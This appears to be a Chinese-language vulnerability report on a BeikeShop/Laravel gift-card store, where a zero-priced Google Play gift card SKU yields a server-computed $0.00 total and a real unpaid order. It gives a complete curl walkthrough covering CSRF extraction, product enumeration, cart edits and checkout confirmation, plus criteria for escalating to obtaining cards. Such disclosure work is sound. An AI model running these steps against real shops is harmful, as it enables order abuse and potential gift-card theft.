# 零价礼品卡 SKU → 服务端自算 $0.00 → POST /checkout/confirm 落真实订单（BeikeShop / Laravel 系）

## 结论边界（先看这段）
- 已成立：price=0 且库存 0 的 SKU 可加购；服务端自行计价 order_total=0.00；POST /checkout/confirm 返回 **HTTP 201** 并生成真实订单（total=0 / cost=0 / status=unpaid）。
- 未成立：订单不自动进入 paid/发卡态；/account/orders/<number> 无 voucher/code/card 字段；/orders/<number>/pay 仍渲染支付表单。故这是「计价与建单逻辑缺陷」，不是「已获卡」。

## 站点性质
- BeikeShop（Laravel）系虚拟商品/礼品卡商城，API：/carts、/checkout、/checkout/confirm
- 会话：session cookie + XSRF-TOKEN / meta[name=csrf-token]；写操作须 X-CSRF-TOKEN + 同源 Referer
- 商品面匿名可读：GET /api/products?page=1..N（price / origin_price / quantity）
- 支付方式选择：PUT /checkout {"payment_method_code":"<code>"}

## 前置（全部自助可得）
1. 自助注册普通账号并登录（拿 session + CSRF）
2. 完成站点要求的 checkout 二次验证绑定（本例 Google Authenticator：POST /google-authenticator/checkout/setup + /verify，自助绑定即可过）
3. 有默认收货/账单地址
4. 一个 payment_method_code（前端 checkout chunk 或 channel 列表里取）

## Step 0 取 CSRF
```bash
curl -sk -b cj.txt -c cj.txt "https://<TARGET>/checkout" | grep -o 'name="csrf-token" content="[^"]*"'
# → <csrf>
```

## Step 1 匿名枚举 price=0 的发卡型 SKU
```bash
for p in $(seq 1 9); do
  curl -sk "https://<TARGET>/api/products?page=$p" -H 'Accept: application/json'
done > products.json
# 关注 price=0 / origin_price=0 且 quantity 可能为 0 的礼品卡 SKU
# 本例命中 sku_id=14343 / product 59（model "Google PLAY 5$"）
```

## Step 2 加购（库存 0 也成功）
```bash
curl -sk -b cj.txt -X POST "https://<TARGET>/carts" \
  -H 'Content-Type: application/json' -H "X-CSRF-TOKEN: <csrf>" \
  -H "Referer: https://<TARGET>/products/59" \
  --data '{"sku_id":14343,"quantity":1,"buy_now":false}'
# 200 {"status":"success","message":"Added To Cart","data":{"id":5790,"product_id":59,
#      "sku":{"id":14343,"model":"Google PLAY 5$","price":0,"quantity":0}}}
```

## Step 3 只留 0 元商品，删掉全部付费 line
```bash
curl -sk -b cj.txt -X DELETE "https://<TARGET>/carts/<paid_line_id>" -H "X-CSRF-TOKEN: <csrf>"
```

## Step 4 服务端计价（关键副证：total 由服务端算，不是客户端传）
```bash
curl -sk -b cj.txt -X PUT "https://<TARGET>/checkout" \
  -H 'Content-Type: application/json' -H "X-CSRF-TOKEN: <csrf>" \
  -H "Referer: https://<TARGET>/checkout" \
  --data '{"payment_method_code":"payssion"}'
# 200 totals=[{"code":"sub_total","amount":0},{"code":"order_total","amount":0,"amount_format":"$0.00"}]
#     carts.amount=0
# 对照：同站实测 PUT /checkout 不接受客户端注入 price/amount/total —— 0 是服务端重算结果
```

## Step 5 下单（转正证据）
```bash
curl -sk -b cj.txt -X POST "https://<TARGET>/checkout/confirm" \
  -H 'Content-Type: application/json' -H "X-CSRF-TOKEN: <csrf>" \
  -H "Referer: https://<TARGET>/checkout" \
  --data '{"comment":"warranty"}'
# HTTP/1.1 201 Created
# {"number":"2026110956414","customer_id":1380,"total":0,"cost":0,"currency_code":"USD",
#  "currency_value":1,"status":"unpaid","payment_method_code":"payssion",
#  "total_format":"$0.00","status_format":"Unpaid","id":4786,"created_at":"..."}
```

## Step 6 订单真值复核
```bash
curl -sk -b cj.txt "https://<TARGET>/account/orders/2026110956414"
# 200：Order Number 2026110956414 / State Unpaid / Order Amount $0.00 /
#      "Google Play US - Google PLAY: Google PLAY 5$; $0.00 x 1 = $0.00"
curl -sk -b cj.txt "https://<TARGET>/checkout/success?order_number=2026110956414"
# 200 "Thank you for your order!" / State Unpaid / $0.00
```

## 判据
- 成立：confirm 返回 2xx 且响应含 number、total=0；/account/orders/<number> 可读且金额 0.00
- 证伪：confirm 返回 4xx（最低金额 / Empty selected products）；或订单被归一化为 >0
- 反向对照：同账号用 0.01 测试商品走同一路径得到 total=0.01 的真实订单，证明 0 不是异常路径

## 阴性边界 / 前置失败原因
- 未完成 checkout 二次验证绑定 → 422 "Verify your Google Authenticator code before creating an order."
- 购物车无可结算商品 → 422 "Empty selected products."（CheckoutService.php:58）
- 缺 X-CSRF-TOKEN 或 Referer → Laravel 419/500，别误判成价格校验
- 只看前端价格展示 → 必须读 PUT /checkout 的 JSON totals
- 源码对照：confirm() 只做地址归属 / 支付插件 / 库存校验，无 total>0 或最低金额判断

## 影响与升级条件
- 可无限量零成本建单，占用订单号与库存锁，为「0 元支付 → 自动发卡」提供完整前置
- 升级为获卡的条件：confirm 后订单自动进入 paid，或 /orders/<number>/pay 能被 0 元支付回调改写状态并产出 voucher/code/card
- 本环境观察到 status=unpaid 且无凭证字段，故按 medium（计价/建单缺陷）报，不主张已获卡